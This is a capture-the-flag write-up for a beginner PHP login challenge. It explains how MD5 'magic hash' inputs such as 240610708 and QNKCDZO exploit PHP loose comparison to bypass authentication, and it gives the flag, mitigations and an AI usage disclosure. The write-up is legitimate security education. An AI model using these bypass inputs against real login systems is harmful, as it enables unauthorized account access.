# Shaastra CTF 2027 – PHP Login

**Team:** PULSE PROTOCOL  
**Participant:** Sangeeth Marisamy  
**Category:** Web  
**Difficulty:** Beginner  
**Points:** 159  
**Status:** Solved

## 1. Challenge Overview

The challenge presented a PHP-based login page titled **SHAASTRA LEGACY VAULT – Authentication Node v0.9.4**.

The description included a hint about MD5 encryption:

> The system status banner brags that encryption is MD5. Maybe that's not just a joke.

The objective was to investigate the authentication mechanism, bypass the login, and retrieve the flag.

## 2. Initial Reconnaissance

I inspected the application using:

```bash
curl -i http://34.100.195.217:8084/
```

The response revealed:
- Web server: Apache 2.4.72 (Debian)
- Backend: PHP 8.6.1
- Authentication through a POST parameter named `password`
- No username field in the login form

While inspecting the HTML source, I discovered:

```html
<!-- Dev Note: The system hash is currently set to figure it out. Need to update to bcrypt soon. -->
```

The page also displayed:

```text
SYSTEM STATUS: ONLINE | ENCRYPTION: MD5 (DEPRECATED)
```

These clues suggested that MD5 hashing was relevant to the authentication logic.

## 3. Authentication Testing

I submitted a test password:

```bash
curl -i -X POST \
-d "password=test" \
http://34.100.195.217:8084/
```

The application responded:

```text
Access Denied! Incorrect password.
```

This confirmed that the application processed the `password` POST parameter.

## 4. Investigating the Vulnerability

The MD5 hint led me to investigate **PHP type juggling and MD5 magic hashes**.

Some MD5 hashes begin with `0e` followed entirely by digits. PHP may interpret these strings as scientific notation when loose comparison (`==`) is used.

Two known examples are:

| Input | MD5 hash |
|---|---|
| `240610708` | `0e462097431906509019562988736854` |
| `QNKCDZO` | `0e830400451993494058024219903391` |

Under PHP's relevant loose-comparison behavior, these hash strings can compare as equal because both represent numeric zero.

### Local Verification

I reproduced the behavior with PHP:

```php
<?php
$a = md5("240610708");
$b = md5("QNKCDZO");

echo "Hash A: $a\n";
echo "Hash B: $b\n";

echo "Loose comparison: ";
var_dump($a == $b);

echo "Strict comparison: ";
var_dump($a === $b);
?>
```

Expected output:

```text
Loose comparison: bool(true)
Strict comparison: bool(false)
```

This demonstrated the magic-hash comparison issue.

## 5. Authentication Bypass

I tested the candidate inputs against the challenge login endpoint and inspected the response for authentication status and the flag.

The application returned:

```text
Access Granted
Shaastra{w0w_u_g03_y03r_a45w3r}
```

Both tested candidates were accepted.

This result supports the hypothesis that the application used an unsafe loose comparison involving MD5 hashes.

## 6. Flag

```text
Shaastra{w0w_u_g03_y03r_a45w3r}
```

## 7. Root Cause and Mitigation

The vulnerability arises when an application uses loose equality (`==`) to compare hash strings that can be interpreted numerically.

Recommended security practices:

- Avoid MD5 for password storage.
- Use PHP's `password_hash()` to securely hash passwords.
- Use `password_verify()` for password verification.
- Use strict comparisons where appropriate.
- Prefer modern password hashing algorithms such as Argon2id or bcrypt.

## 8. Conclusion

This challenge demonstrated how PHP type juggling and MD5 magic hashes can lead to authentication bypass.

By examining the HTML source, identifying the MD5 hint, reproducing the comparison behavior locally, and testing the authentication endpoint, I successfully retrieved the flag.

**Challenge Status: SOLVED**
## AI Usage Disclosure

AI assistance was used for challenge analysis, technical explanations, debugging, and writeup preparation.

**AI Tool:** ChatGPT  
**Conversation Reference:** https://chatgpt.com/share/6b255f0e-4d88-83e8-b6bf-51dd7540280f

Only chat-based AI assistance was used. No agentic AI tools were used.
